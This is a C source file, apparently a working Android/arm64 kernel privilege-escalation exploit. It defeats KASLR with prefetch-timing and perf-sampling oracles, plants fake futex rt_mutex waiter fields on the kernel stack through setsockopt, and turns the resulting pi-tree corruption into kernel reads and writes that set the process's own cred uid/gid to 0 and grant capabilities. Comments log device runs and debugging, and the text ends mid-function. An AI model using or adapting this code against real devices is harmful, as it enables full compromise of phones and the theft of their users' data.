#include "common.h"
#include <linux/perf_event.h>

#include <sys/socket.h>
#include <netinet/in.h>

#ifndef MCAST_JOIN_SOURCE_GROUP
#define MCAST_JOIN_SOURCE_GROUP 46
#endif

/* One fire per boot: the walk's re-enqueue re-links the waiter into the
 * real task's pi_waiters with the planted links, so every later fire
 * walks a corrupted tree (see docs/OPEN_PROBLEM.md). */
#define SLIDE_MAX_ATTEMPTS 1
#define SLIDE_CONSUME_DELAY 2000
#define SLIDE_CONSUME_USEC 0

/* ---------------- setsockopt-MCAST stamp overlay (z3q stack geometry) ----
 * The waiter (do_futex inlined rt_waiter) sits at SP0-0x190. The
 * IPPROTO_IP MCAST_JOIN_SOURCE_GROUP path copies a 264-byte
 * struct group_source_req to do_ip_setsockopt's frame at sp+0x20, so the
 * gsr lands 0x80 below the waiter: waiter field F is at gsr+0x80+F.
 *
 *   waiter: __arm64_sys_futex      0x70
 *           do_futex               0x1e0   rt_waiter at +0xc0
 *           -> SP0-0x70-0x1e0+0xc0 = SP0-0x190
 *   stamp:  __arm64_sys_setsockopt 0x50
 *           sock_common_setsockopt 0x10
 *           udp_setsockopt         0x10
 *           ip_setsockopt          0x30
 *           do_ip_setsockopt       0x190  gsr copy at +0x20
 *           -> SP0-0x230+0x20      = SP0-0x210
 *
 * The two jopp_springboard_blr_x8 hops add NOTHING: each is
 * `stp x16,xzr,[sp,#-0x10]!` ... `ldp x16,xzr,[sp],#0x10` ... `br x8`,
 * so it pops its frame before the tail branch and the callee enters at the
 * caller's sp (raw encodings a9bf7ff0 / a8c17ff0 / d61f0100). Counting
 * them as 0x10 each gives the wrong 0x250 chain and 0xa0 delta, which
 * plants the tree_entry 0x20 above the waiter and never erases it — every
 * fire then walked stale fields (all the 2026-11-05 run logs end at the
 * sched_setattr with no post-fire line).
 *
 * The family/port validation happens AFTER the copy, so its EINVAL return
 * is irrelevant to the stamp. The pselect overlay cannot work on this
 * build (its fd_set window ends above tree_entry). */
#define STAMP_GSR_WAITER_OFF 0x80
/* runtime overrides used by the device probes (see docs/OPEN_PROBLEM.md) */
static int slide_stamp_off = STAMP_GSR_WAITER_OFF;
#define STAMP_BUF_SZ 264
#define STAMP_ROUNDS 200000

static int slide_stamp_fd = -1;
static char slide_stamp_buf[STAMP_BUF_SZ];

static uint32_t slide_f_wait;
static uint32_t slide_f_pi_target;
static uint32_t slide_f_pi_chain;
static atomic_int slide_waiter_ready;
static atomic_int slide_waiter_waiting;
static atomic_int slide_owner_started;
static atomic_int slide_route_done;
static atomic_int slide_waiter_tid;
static atomic_int slide_consume_calls;
static atomic_int slide_consume_go;
static atomic_int slide_consume_seen;
static atomic_int slide_consume_lost;
static atomic_int slide_consume_stop;
static atomic_int slide_consume_sched_ok;
static atomic_int slide_consume_last_sched_ret;
static atomic_int slide_consume_last_sched_errno;
/* per-fire slide hypothesis delta in 2MB units (set by the consumer
 * before each sched_setattr; the stamp loop re-plants with it). The
 * oracle's answer proved to place the mirror on a zeroed .bss page (the
 * walk's trylock succeeds every time) but W1 never lands in the boot_id
 * slot — the mirror-in-.bss geometry pins the true slide to
 * {guess-2MB, guess, guess+2MB}, so the fires sweep those three. */
static atomic_int slide_fire_k;
/* Fresh mirror page per fire: the walk leaves its rbtree in the fake
 * lock, so reusing one page for a second fire walks garbage. */
static atomic_int slide_fire_idx;
/* while set, the stamp loop stops issuing setsockopt and spins in
 * userspace: the planted waiter fields are RESIDENT (the waiter thread
 * is parked in pause() whose frames stay above the region), so the
 * walk triggered by the consumer's sched_setattr reads one consistent
 * planted set instead of racing the 264-byte copy (runs 19-27: ~1/3 of
 * fires panicked from mid-copy torn reads — those panics carry no
 * information about the slide hypothesis under test). */
static atomic_int slide_stamp_hold;
/* Halt channel: the waiter blocks here after its last stamp so the stamped
 * region sits ABOVE the current SP for as long as the consumer needs. */
static int slide_halt_pipe[2] = {-1, -1};
/* Set by the stamper once it observes hold: the consumer waits for it so
 * the freeze->fire gap is microseconds. The stamped region sits on the
 * waiter's kernel stack and any EL0 IRQ entry frame lands there too; a 2ms
 * gap (measured) loses the stamp in ~half the runs. */
static atomic_int slide_stamp_halted;
static atomic_int slide_self_fired;
static char slide_stock_bootid[64];
static int slide_stock_bootid_len;
static uint64_t slide_slide;   /* per-boot KASLR slide (prefetch oracle) */


/* ---------------- per-boot KASLR slide oracle (EL0 prefetch TLB timing) ----
 * No KPTI on this SoC, so kernel mappings live in every user process's TTBR1
 * tables. A burst of PRFM on one VA times ~5 when the page is TLB-resident
 * vs 14-22 when every PRFM walks and fails. Cold-mapped pages are invisible
 * (Cortex-A77 does not fill the TLB for permission-failing EL0 prefetches),
 * but the image's first 2MB holds the exception vectors (+0x2000), which
 * are hot on every timer interrupt. The image base is 2MB-aligned and lives
 * inside the vmalloc region, so sweeping that region at 2MB steps finds
 * exactly one candidate cluster; its first slot is the image base.
 * Zero crash risk: PRFM is a non-faulting hint. (tools/prefetch_probe.c is
 * the standalone twin of this code.) */
/* Single-shot first-touch timing: ONE 64-PRFM burst, no retries. A
 * retry loop self-installs the TLB entry on the first burst (speculative
 * walk) and then measures its own install as "hot" — best-of-N timing
 * degenerates into a *mapped-ness* oracle, and the vmalloc region below
 * the image is heavily mapped, so the "lowest hot trio" rule returned a
 * vmalloc window instead of the image base. First-touch timing cannot
 * false-ACCEPT (a walk costs >= 14 ticks); it can only false-reject
 * (interrupt hiccup), which the outer per-core/per-round retries absorb.
 * The three anchor grids (+0x2000 / +0x1980000 / +0x2b87000 at 2MB
 * steps) are mutually disjoint (their pairwise deltas are not 2MB
 * multiples), so a single scan touches each page exactly once and never
 * warms another hypothesis's anchor. */
static uint64_t slide_prefetch_first(uint64_t va)
{
    uint64_t t0, t1;
    asm volatile("isb\nmrs %0, cntvct_el0" : "=r"(t0));
    for (int i = 0; i < 64; i++)
        asm volatile("prfm pldl1keep, [%0]" :: "r"(va) : "memory");
    asm volatile("isb\nmrs %0, cntvct_el0" : "=r"(t1));
    return t1 - t0;
}

/* Tolerant pin: hotplug-offline big cores fail with EINVAL — skip them
 * instead of dying (SYSCHK-pin would exit the whole process). */
static int slide_try_pin_core(size_t core)
{
    cpu_set_t cpuset;
    CPU_ZERO(&cpuset);
    CPU_SET(core, &cpuset);
    return sched_setaffinity(0, sizeof(cpuset), &cpuset) == 0;
}

/* Burn cycles for a couple of seconds so the scheduler hotplugs the big
 * cluster online (the A55 cluster's TLB never serves EL0 prefetches from
 * kernel image entries; the A77 cluster does). */
static void *slide_hotplug_spinner(void *arg __attribute__((unused)))
{
    struct timespec deadline;
    SYSCHK(clock_gettime(CLOCK_MONOTONIC, &deadline));
    deadline.tv_sec += 3;
    for (;;) {
        struct timespec now;
        SYSCHK(clock_gettime(CLOCK_MONOTONIC, &now));
        if (now.tv_sec > deadline.tv_sec ||
            (now.tv_sec == deadline.tv_sec && now.tv_nsec >= deadline.tv_nsec)) {
            return NULL;
        }
        for (int i = 0; i < 100000; i++) {
            __asm__ volatile("nop");
        }
    }
}

static void slide_wake_big_clusters(void)
{
    pthread_t th[8];
    int n = (int)(sizeof(th) / sizeof(th[0]));
    for (int i = 0; i < n; i++) {
        if (pthread_create(&th[i], NULL, slide_hotplug_spinner, NULL) != 0) {
            n = i;
            break;
        }
    }
    for (int i = 0; i < n; i++) {
        pthread_join(th[i], NULL);
    }
}

/* Grid-A scan on the CURRENT core. Returns the image base VA or ~0.
 *
 * The anchor is the exception-vectors page: every interrupt AND every
 * syscall i-fetches the vectors at image_base+0x2000, so on a core that
 * executes anything, that page is TLB-resident. The scan does its own
 * syscalls (getpid) before and during the sweep to keep the vectors page
 * AND the sys_call_table page (image_base+0x1980000, read by every
 * syscall) AND the jiffies page (image_base+0x2b87000: nm gives jiffies =
 * 0xffffff8008287180, i.e. link+0x2b87180; the 0x2c07000 value in the
 * previous commit was a typo that probed keyring .data instead, and the
 * 0x80180 away whose hotness tracked system activity, not the tick —
 * the oracle "succeeded" on busy boots and went blind on idle ones
 * without ever validating jiffies). A pinned, running core takes its
 * tick, so the true jiffies page is always TLB-hot on the probing core.
 * syscall) hot on the probing core — an idle phone suspend-cycles and
 * flushes the TLB, so a silent sweep measures nothing (run 13).
 *
 * The rule: the LOWEST 2MB slot whose +0x2000, +0x1980000 and +0x2b87000
 * pages all pass a FIRST-TOUCH timing (< 10 ticks, no retry — see
 * slide_prefetch_first) is the image base: only the TRUE hypothesis's
 * trio is naturally TLB-hot on a syscall-issuing, tick-taking core
 * (vectors + sys_call_table warmed by our own getpid, jiffies by the
 * local tick); everything else is cold before its first probe and a
 * walk costs >= 14 ticks. The three anchor grids are mutually disjoint,
 * so the scan touches each page exactly once and cannot warm another
 * hypothesis's anchor. */
static uint64_t slide_scan_image_base(void)
{
    const uint64_t link = KIMAGE_TEXT_BASE;
    /* absolute VA cap: keep an image-size margin below the linear map
     * base (compare against va itself, which is an absolute VA — the
     * earlier PO-link-0x4200000 form computed a LENGTH and the loop
     * folded to dead code, every scan "saw nothing") */
    const uint64_t limit = 0xffffffc000000000ULL - 0x4200000ULL;
    for (int i = 0; i < 32; i++) {
        (void)getpid();
    }
    uint64_t probed = 0, first = ~0ULL;
    int candidates = 0;
    for (uint64_t va = link; va < limit; va += 0x200000ULL) {
        if ((++probed & 0x3f) == 0) {
            (void)getpid();
        }
        uint64_t tv = slide_prefetch_first(va + 0x2000ULL);
        if (tv < 10) {
            /* a syscall reads the TRUE hypothesis's sys_call_table page, so
             * this getpid() warms exactly the page the anchor should see hot */
            (void)getpid();
            uint64_t ts = slide_prefetch_first(va + 0x1980000ULL);
            uint64_t tj = slide_prefetch_first(va + 0x2b87000ULL);
            if (ts < 10 && tj < 10) {
                pr_success("slide oracle trio va=%016llx\n",
                           (unsigned long long)va);
                if (candidates == 0)
                    first = va;
                candidates++;
            }
        }
    }
    pr_info("slide oracle scan done candidates=%d first=%016llx\n",
            candidates, (unsigned long long)first);
    return first;
}

/* ---------------- perf-based slide (authoritative) ----------------
 * perf_event_paranoid is -1 on this build, so an unprivileged process can
 * sample its own kernel time (exclude_user=1) and read the interrupted
 * kernel PC. Those PCs are LINK + slide + offset with the slide 2MB
 * aligned, so requiring each PC to fall inside a function that a getpid
 * loop (plus tick and idle) really executes pins the slide to one
 * hypothesis: slide_hot[] covers ~9KB of the 25MB .text.
 * Read-only: no kernel state is touched, so this probe cannot panic. */

/* Link-relative ranges of the functions such a workload executes, from
 * the shipped vmlinux symbol table. */
static const uint32_t slide_hot[][2] = {
    {0x004580, 0x004800},    /* el0_svc */
    {0x01b824, 0x01b8b4},    /* el0_svc_handler */
    {0x01b8b4, 0x01ba3c},    /* el0_svc_common */
    {0x054b54, 0x054b84},    /* __arm64_sys_getpid */
    {0x07ad54, 0x07af3c},    /* scheduler_tick */
    {0x009eac, 0x00a094},    /* arch_cpu_idle */
    {0x010d0ac, 0x010d214},  /* tick_sched_timer */
    {0x18d7acc, 0x18d8814},  /* __schedule */
};

static int slide_in_hot(uint64_t off)
{
    for (size_t i = 0; i < sizeof(slide_hot) / sizeof(slide_hot[0]); i++)
        if (off >= slide_hot[i][0] && off < slide_hot[i][1])
            return 1;
    return 0;
}

static int slide_perf_samples(uint64_t *ips, int max)
{
    struct perf_event_attr attr;
    memset(&attr, 0, sizeof(attr));
    attr.type = PERF_TYPE_SOFTWARE;
    attr.size = sizeof(attr);
    attr.config = PERF_COUNT_SW_CPU_CLOCK;
    attr.sample_period = 20000;
    attr.sample_type = PERF_SAMPLE_IP;
    attr.exclude_user = 1;
    attr.exclude_hv = 1;
    int fd = (int)syscall(SYS_perf_event_open, &attr, 0, -1, -1, 0);
    if (fd < 0) {
        pr_warning("slide perf: open errno=%d\n", errno);
        return -1;
    }
    long pg = sysconf(_SC_PAGESIZE);
    void *buf = mmap(NULL, (size_t)pg * 9, PROT_READ | PROT_WRITE, MAP_SHARED,
                     fd, 0);
    if (buf == MAP_FAILED) {
        close(fd);
        return -1;
    }
    /* getpid-dominant: the samples then land in the known syscall-path
     * functions plus the tick and the idle loop. */
    volatile unsigned long x = 0;
    for (int i = 0; i < 400000; i++)
        x += (unsigned long)syscall(SYS_getpid);
    (void)x;
    struct perf_event_mmap_page *meta = buf;
    char *data = (char *)buf + pg;
    uint64_t head = meta->data_head, tail = 0;
    int n = 0;
    while (tail < head && n < max) {
        struct perf_event_header *h =
            (void *)(data + (tail % ((uint64_t)pg * 8)));
        if (h->size == 0 || tail + h->size > head)
            break;
        if (h->type == PERF_RECORD_SAMPLE)
            ips[n++] = *(uint64_t *)((char *)h + sizeof(*h));
        tail += h->size;
    }
    munmap(buf, (size_t)pg * 9);
    close(fd);
    return n;
}

static uint64_t slide_perf_find_slide(void)
{
    static uint64_t ips[4096];
    int n = slide_perf_samples(ips, (int)(sizeof(ips) / sizeof(ips[0])));
    if (n < 32)
        return ~0ULL;
    if (getenv("GHOSTLOCK_DUMP_IPS")) {
        int fd = open("/data/local/tmp/ips.txt",
                      O_WRONLY | O_CREAT | O_TRUNC | O_CLOEXEC, 0644);
        if (fd >= 0) {
            for (int i = 0; i < n; i++) {
                char b[32];
                int l = snprintf(b, sizeof(b), "%016llx\n",
                                 (unsigned long long)ips[i]);
                if (write(fd, b, (size_t)l) != l)
                    break;
            }
            close(fd);
        }
    }
    uint64_t best = ~0ULL, second = ~0ULL;
    int best_hits = -1, second_hits = -1;
    for (int64_t sl = -0x40000000LL; sl < 0x40000000LL; sl += 0x200000LL) {
        int hits = 0;
        for (int i = 0; i < n; i++)
            if (slide_in_hot(ips[i] - (KIMAGE_TEXT_BASE + (uint64_t)sl)))
                hits++;
        if (hits > best_hits) {
            second_hits = best_hits;
            second = best;
            best_hits = hits;
            best = (uint64_t)sl;
        } else if (hits > second_hits) {
            second_hits = hits;
            second = (uint64_t)sl;
        }
    }
    pr_info("slide perf: samples=%d best=%016llx hits=%d next=%016llx hits=%d\n",
            n, (unsigned long long)best, best_hits,
            (unsigned long long)second, second_hits);
    if (best_hits < n / 4) {
        pr_warning("slide perf: only %d/%d samples in known functions\n",
                   best_hits, n);
        return ~0ULL;
    }
    if (second_hits * 4 > best_hits) {
        pr_warning("slide perf: ambiguous (%d vs %d)\n", best_hits,
                   second_hits);
        return ~0ULL;
    }
    return best;
}

/* Best-of-4 burst: the retry self-installs the TLB entry on a *mapped*
 * page, so this measures mapped-ness rather than hotness. */
static uint64_t slide_prefetch_best(uint64_t va)
{
    uint64_t best = ~0ULL;
    for (int r = 0; r < 4; r++) {
        uint64_t t = slide_prefetch_first(va);
        if (t < best)
            best = t;
    }
    return best;
}

/* GHOSTLOCK_DIAG=1: dump raw per-slot data for the vmalloc/image region so
 * the slide can be reasoned about offline: mapped-ness (best-of-4) and the
 * three anchor first-touch timings for every 2MB hypothesis. */
static void slide_diag_dump(void)
{
    const uint64_t hi = VMEMMAP_START - 0x4100000ULL;
    for (uint64_t va = KIMAGE_TEXT_BASE; va < hi; va += 0x200000ULL) {
        uint64_t a = slide_prefetch_first(va + 0x2000ULL);
        uint64_t b, c, d;
        /* warm the anchors we can force: sys_call_table by a syscall,
         * random_table by reading the boot_id sysctl */
        (void)syscall(SYS_getpid);
        b = slide_prefetch_first(va + 0x1980000ULL);
        c = slide_prefetch_first(va + 0x2b87000ULL);
        {
            int fd = open("/proc/sys/kernel/random/boot_id", O_RDONLY | O_CLOEXEC);
            if (fd >= 0) {
                char buf[8];
                (void)read(fd, buf, sizeof(buf));
                close(fd);
            }
        }
        d = slide_prefetch_first(va + 0x2c4d000ULL);
        pr_info("DIAG %016llx a=%llu b=%llu c=%llu d=%llu\n",
                (unsigned long long)va, (unsigned long long)a,
                (unsigned long long)b, (unsigned long long)c,
                (unsigned long long)d);
    }
}

static uint64_t slide_oracle_find_slide(void)
{
    /* Grid-A image-base rule (run-11..13 lessons): probe the +0x2000 page
     * of every 2MB slot (link + s*2MB + 0x2000) — the exception-vectors
     * page of each slide hypothesis. The vectors page is i-fetched on
     * every interrupt and every syscall, so the TRUE hypothesis's page is
     * TLB-resident on any active core; the scan keeps it (and the
     * sys_call_table / jiffies anchor pages) warm with its own getpid()
     * traffic. Grid-A VAs below the image land in the empty vmalloc gap
     * and read cold, so the LOWEST hot slot IS the image base. The old
     * grid-B rule (sys_call_table + jiffies pages, lowest dual-confirmed)
     * mis-fired twice: on run-11's boot a coincidental in-image pair at
     * s=0 beat the true slide 0x200000, and every planted VA being 2MB
     * off made the erase walk fault at its first deref of the "mirror";
     * and a silent full-span sweep on an idle (suspend-cycling) system
     * measures everything cold.
     *
     * TLB visibility is also per-cluster and hotplug-dependent: on this
     * device the A55 cluster serves EL0 prefetches from kernel entries
     * while an idle A77 often does not, and the big cores hotplug-off at
     * idle — so skip unpinnable cores, and if no online core sees the
     * anchors, spin for a few seconds to force the big cluster online
     * and retry. */
    int ncpu = (int)sysconf(_SC_NPROCESSORS_ONLN);
    if (ncpu < 1) {
        ncpu = 1;
    }
    for (int round = 0; round < 4; round++) {
        if (round > 0) {
            pr_info("slide oracle: waking the big cluster (round %d)\n",
                    round);
            slide_wake_big_clusters();
        }
        for (int core = 0; core < ncpu; core++) {
            if (!slide_try_pin_core((size_t)core)) {
                pr_info("slide oracle: core %d offline\n", core);
                continue;
            }
            /* The single-scan answer is not stable (2026-11-06 device
             * session: the same boot returned 0x200000 and 0x400000 on
             * consecutive runs), so require three consecutive scans to
             * agree before a hypothesis is accepted. */
            uint64_t base = slide_scan_image_base();
            if (base != ~0ULL) {
                for (int v = 0; v < 2; v++) {
                    uint64_t again = slide_scan_image_base();
                    if (again != base) {
                        pr_info("slide oracle: unstable %016llx vs %016llx\n",
                                (unsigned long long)base,
                                (unsigned long long)again);
                        base = ~0ULL;
                        break;
                    }
                }
            }
            if (base == ~0ULL) {
                pr_info("slide oracle: core %d sees no stable image base\n",
                        core);
                continue;
            }
            uint64_t slide = base - KIMAGE_TEXT_BASE;
            pr_success("slide oracle: slide=%016llx base=%016llx core=%d\n",
                       (unsigned long long)slide, (unsigned long long)base,
                       core);
            pin_to_core(CORE);
            return slide;
        }
    }
    pin_to_core(CORE);
    pr_warning("slide oracle: no core saw a 3-hot image base cluster\n");
    return ~0ULL;
}

static void slide_capture_stock_bootid(void) {
  int fd = open("/proc/sys/kernel/random/boot_id", O_RDONLY | O_CLOEXEC);
  if (fd < 0) {
    slide_stock_bootid_len = -1;
    return;
  }
  ssize_t n = read(fd, slide_stock_bootid, sizeof(slide_stock_bootid) - 1);
  close(fd);
  if (n <= 0) {
    slide_stock_bootid_len = -1;
    return;
  }
  slide_stock_bootid[n] = 0;
  while (n > 0 && slide_stock_bootid[n - 1] == '\n') {
    slide_stock_bootid[--n] = 0;
  }
  slide_stock_bootid_len = (int)n;
  pr_info("slide stock boot_id captured len=%zd\n", n);
}

/* Rebuild the planted waiter fields for one slide hypothesis. k is in
 * 2MB units relative to the oracle's slide. Only the W1/W2 targets
 * (C = boot_id slot, P = loggers) ride the sweep: the mirror is pinned
 * to the oracle's slide because ANY zeroed .bss page works as the fake
 * rt_mutex (0xc2f0000 verified zeroed every boot), while a swept mirror
 * walks off the image tail and trylocks unmapped/module memory (run 25:
 * k=4's mirror faulted before the erase). */
/* ---- read chain ----
 * Every step is one boot_id-gadget read. Instead of walking the whole
 * task list, the first steps locate the race child (newest task, comm
 * "glxchild") and read its real_parent (0x650, verified in PORTING.md),
 * which is the exploit task itself ("glx9z3q").
 *
 * steps:
 *   0  init_task.tasks.prev -> newest task node (task = node - 0x540)
 *   1  task->cred (849176 = 0x7f8). GHOSTLOCK_VERIFY inserts a comm read
 *      (0x800) first and only then reads the cred.
 *   2  gadget writes: uid/gid = 0 (offset 4), cap_effective = the
 *      CAPS_VALUE_VA mask (offset 0x38). The cred struct is patched in
 *      place, so no pointer, refcount or LSM blob is replaced.
 */
static uint64_t slide_chain_node, slide_chain_task;
static uint64_t slide_chain_payva;
static uint64_t slide_chain_cred;
static int slide_chain_verify;
static int slide_chain_phase, slide_chain_done;
static int slide_chain_parent_target = 0;  /* 0 = the race child (3 fires) */
static volatile uint64_t slide_chain_wp, slide_chain_wl;
static uint64_t slide_chain_caps_want;
static volatile int slide_chain_active;
static atomic_int slide_chain_finished;
static int slide_chain_fires;

#define CHAIN_TASKS_OFF    0x540ULL
#define CHAIN_TASKS_PREV   0x548ULL
#define CHAIN_REAL_PARENT  0x650ULL
#define CHAIN_MM_OFF       0x590ULL
#define CHAIN_PGD_OFF      0x58ULL
#define CHAIN_COMM_OFF     0x800ULL
#define CHAIN_COMM_VAL     0x0071337a39786c67ULL /* "glx9z3q" */
#define CHAIN_CHILD_VAL    0x646c696863786c67ULL /* "glxchild" */
#define CHAIN_MEMSTART     0xffffff800a4c04c0ULL
#define CHAIN_PAGE_OFFSET  0xffffffc000000000ULL
#define CHAIN_PTE_MASK     0x0000fffffffff000ULL

static uint64_t slide_chain_last_by_step[16];
static int slide_chain_last_valid_by_step[16], slide_chain_retry;
/* Every accepted value, so a fire that misses can be caught: a missed fire
 * leaves the boot_id slot on the previous step's target, which serves the
 * previous step's value again - a pointer that passes the range check and
 * is only obvious because it duplicates an earlier step. (Device runs 7
 * and 10 of the 2026-11-10 batch both accepted the *node* address as the
 * cred, then stored cap_effective into task+0x540+0x38.) */
static uint64_t slide_chain_seen[24];
static int slide_chain_seen_n;

static int slide_chain_stale(uint64_t v) {
  for (int i = 0; i < slide_chain_seen_n; i++)
    if (slide_chain_seen[i] == v)
      return 1;
  return 0;
}

/* A missed fire leaves the data slot on its previous target, so an exact
 * repeat of the same step's previous value means nothing landed. Pointer
 * steps must return a canonical kernel VA; the comm step must not. */
static int slide_chain_bad(uint64_t v, int step) {
  if (step == 5 || step == 8)
    return 0; /* compared exactly by the caller, never a pointer step */
  int comm_step = (step == 1 && slide_chain_verify &&
                   !slide_chain_parent_target);
  if (step < 16 && slide_chain_last_valid_by_step[step] &&
      v == slide_chain_last_by_step[step])
    return 1;
  if (step < 3 && slide_chain_stale(v))
    return 1; /* a repeat of an earlier step's value: this fire missed */
  if (comm_step)
    return v >= KERNELSNITCH_IDENTITY_START;  /* comm is ASCII, never a VA */
  return v < KERNELSNITCH_IDENTITY_START;     /* pointer steps */
}

/* Which phases carry a store (rather than a read through the boot_id
 * gadget). Getting this wrong silently turns a store into a read of
 * address 0, which is how the phase 9/10 fires were mis-stamped. */
static int slide_chain_is_store(int ph) {
  return ph == 3 || ph == 4 || ph == 6 || ph == 9 || ph == 10;
}

static uint64_t slide_chain_addr(void) {
  switch (slide_chain_phase) {
  case 0:
    return slide_chain_node + CHAIN_TASKS_PREV;
  case 1:
    if (slide_chain_parent_target)
      return slide_chain_task + CHAIN_REAL_PARENT;
    return slide_chain_verify ? slide_chain_task + CHAIN_COMM_OFF
                              : slide_chain_task + CHAIN_CRED_OFF;
  case 2:
    return slide_chain_task + CHAIN_CRED_OFF;
  case 5:
    return slide_chain_cred + CRED_CAP_EFF_OFF;
  case 8:
    return slide_chain_wl; /* control: read the store's target instead */
  default:
    return 0; /* the store phases carry no read address */
  }
}

static void slide_chain_arm(int phase) {
  switch (phase) {
  case 3:
    /* uid/gid = 0. P = 0 takes rb_erase_cached's parent==0 branch: one
     * store, *(T) = 0, no second dereference (its tree-root write lands
     * in the zeroed mirror page). Every non-zero P makes the erase read
     * *(P+0x10) as an rb parent, and that read is what faulted on every
     * caps fire so far. */
    if (getenv("GHOSTLOCK_STOREREAD")) {
      /* control: the 3rd fire reads the target instead of storing to it */
      slide_chain_wl = slide_chain_cred + CRED_UID_OFF;
      slide_chain_phase = 8;
      break;
    }
    if (getenv("GHOSTLOCK_SAFESTORE")) {
      /* control: the same P=0 store aimed at a zeroed page instead of the
       * cred, to separate "store panics" from "cred change panics". */
      slide_chain_wl = SLIDE_MIRROR_LOCK_IMAGE + slide_slide + 0x800ULL;
      slide_chain_wp = 0;
      break;
    }
    slide_chain_wl = slide_chain_cred + CRED_UID_OFF;
    slide_chain_wp = 0;
    break;
  case 4:
    /* cap_effective = the low 38 bits of P, and P doubles as the rb
     * parent, so it must be mapped with P+0x10 readable: the image's
     * verified-zero .bss tail (link 0xc100000 + 0x1ff) gives caps
     * 0..8 (CHOWN..SETPCAP) plus 20/26/27. */
    slide_chain_caps_want = SLIDE_MIRROR_LOCK_IMAGE + slide_slide + 0x1ffULL;
    slide_chain_wl = slide_chain_cred + CRED_CAP_EFF_OFF;
    slide_chain_wp = slide_chain_caps_want;
    break;
  }
  slide_chain_phase = phase;
}

static void slide_chain_feed(uint64_t v) {
  int step = slide_chain_phase;
  if (slide_chain_done)
    return;
  if (step == 8) {
    pr_success("slide CHAIN readT=%016llx (3rd fire was a READ)\n",
               (unsigned long long)v);
    slide_chain_done = 1;
    return;
  }
  if (step == 5) {
    if (v == slide_chain_caps_want) {
      pr_success("slide CHAIN ROOT cred=%016llx task=%016llx "
                 "cap_eff=%016llx (readback)\n",
                 (unsigned long long)slide_chain_cred,
                 (unsigned long long)slide_chain_task,
                 (unsigned long long)v);
      slide_chain_done = 1;
    } else {
      pr_warning("slide CHAIN caps readback=%016llx (store missed)\n",
                 (unsigned long long)v);
    }
    return;
  }
  if (step >= 3) {
    /* A store carries no readback of its own. */
    pr_success("slide CHAIN WRITE ph=%d val=%016llx at=%016llx "
               "cred=%016llx\n",
               step, (unsigned long long)slide_chain_wp,
               (unsigned long long)slide_chain_wl,
               (unsigned long long)slide_chain_cred);
    if (step == 3 && getenv("GHOSTLOCK_CAPSWRITE")) {
      slide_chain_arm(4);
      return;
    }
    slide_chain_done = 1;
    return;
    if (getenv("GHOSTLOCK_CAPSREAD")) {
      slide_chain_arm(5);
      return;
    }
    slide_chain_done = 1;
    return;
  }
  if (slide_chain_bad(v, step)) {
    /* Do not retry on the same dangle: each extra fire walks pi trees the
     * previous fire already corrupted. Abort, park, and let the parent fork
     * a fresh child with a fresh dangle. */
    pr_warning("slide CHAIN miss step=%d val=%016llx (abort)\n", step,
               (unsigned long long)v);
    slide_chain_done = -1;
    return;
  }
  slide_chain_retry = 0;
  if (step < 16) {
    slide_chain_last_by_step[step] = v;
    slide_chain_last_valid_by_step[step] = 1;
  }
  if (step < 3 && slide_chain_seen_n < 24)
    slide_chain_seen[slide_chain_seen_n++] = v;
  switch (step) {
  case 0:
    slide_chain_node = v;
    slide_chain_task = v - CHAIN_TASKS_OFF;
    if (getenv("GHOSTLOCK_CHAIN")) {
      /* The newest task is this child's own waiter thread, which shares
       * the process cred, so the steps below patch OUR cred. */
      pr_success("slide CHAIN task=%016llx\n",
                 (unsigned long long)slide_chain_task);
    }
    slide_chain_phase = 1;
    break;
  case 1:
    if (slide_chain_parent_target) {
      /* The newest task is a thread of the race child; its real_parent is
       * the process that forked it, i.e. THIS task. */
      slide_chain_task = v;
      pr_success("slide CHAIN parent task=%016llx\n",
                 (unsigned long long)v);
      slide_chain_phase = 2;
      break;
    }
    if (slide_chain_verify) {
      if (v == CHAIN_CHILD_VAL || v == CHAIN_COMM_VAL) {
        slide_chain_phase = 2;
      } else {
        pr_warning("slide CHAIN comm mismatch %016llx\n",
                   (unsigned long long)v);
        slide_chain_phase = 0;
      }
      break;
    }
    slide_chain_cred = v;
    if (getenv("GHOSTLOCK_CHAIN")) {
      /* Store value q0 must be a *mapped* address: with a small value the
       * erase takes rb_erase's parent == 0 branch, which writes the target
       * into the tree root - for the pi_tree erase that is the real task's
       * pi_waiters.rb_node, and the next pi walk panics on it. A zeroed
       * .bss page keeps the walk harmless and its low 38 bits are the caps
       * mask reported in cap_effective. */
      /* Store value q0 doubles as an rb parent that the erase walks up
       * through, so it must point at zeroed memory: the image .bss tail
       * page. Its low 38 bits then are the caps mask (0..8: CHOWN..
       * SETPCAP, plus 20/26/27). */
      slide_chain_caps_want = SLIDE_MIRROR_LOCK_IMAGE + slide_slide + 0x1ffULL;
      slide_chain_wl = slide_chain_cred + CRED_CAP_EFF_OFF;
      slide_chain_wp = slide_chain_caps_want;
      slide_chain_phase = 4;
      pr_success("slide CHAIN cred=%016llx task=%016llx caps_at=%016llx "
                 "value=%016llx\n",
                 (unsigned long long)slide_chain_cred,
                 (unsigned long long)slide_chain_task,
                 (unsigned long long)slide_chain_wl,
                 (unsigned long long)slide_chain_wp);
      break;
    }
    pr_success("slide CHAIN cred=%016llx task=%016llx\n",
               (unsigned long long)slide_chain_cred,
               (unsigned long long)slide_chain_task);
    slide_chain_arm(3);
    break;
  case 2:
    slide_chain_cred = v;
    pr_success("slide CHAIN cred=%016llx task=%016llx (verified)\n",
               (unsigned long long)slide_chain_cred,
               (unsigned long long)slide_chain_task);
    slide_chain_arm(3);
    break;
  }
  pr_info("slide CHAIN step=%d val=%016llx task=%016llx done=%d\n", step,
          (unsigned long long)v, (unsigned long long)slide_chain_task,
          slide_chain_done);
}

static void slide_stamp_build(int k) {
  uint64_t sweep = slide_slide + (uint64_t)(int64_t)k * 0x200000ULL;
  /* P = the leak pair the boot_id readback will serve (see
   * SLIDE_READ_PAIR_OFF in target.h): the qword pair below the
   * boot_id entry's .data slot — q1 = the "boot_id" procname pointer
   * (link 0xffffff800a209a37 + slide), so the readback leaks the
   * slide directly. Other P candidates fail: &loggers[0][0] has a
   * zero byte 8 at runtime (proc_do_uuid regenerates instead of
   * serving, run 36), linux_banner is .rodata (W2's *(P+8)=C write
   * faults read-only, run 37), and the boot_id entry's own
   * proc_handler slot must never be P (W2 would corrupt it and the
   * next sysctl read would call a data address as a function). */
  uint64_t leak_p = SLIDE_READ_PAIR_IMAGE + sweep;
  uint64_t bootid_data = SLIDE_RANDOM_BOOT_ID_DATA_IMAGE + sweep;
  uint64_t mirror = SLIDE_MIRROR_LOCK_IMAGE + slide_slide +
                   0x1000ULL * (uint64_t)(atomic_load(&slide_fire_idx) & 511);
  {
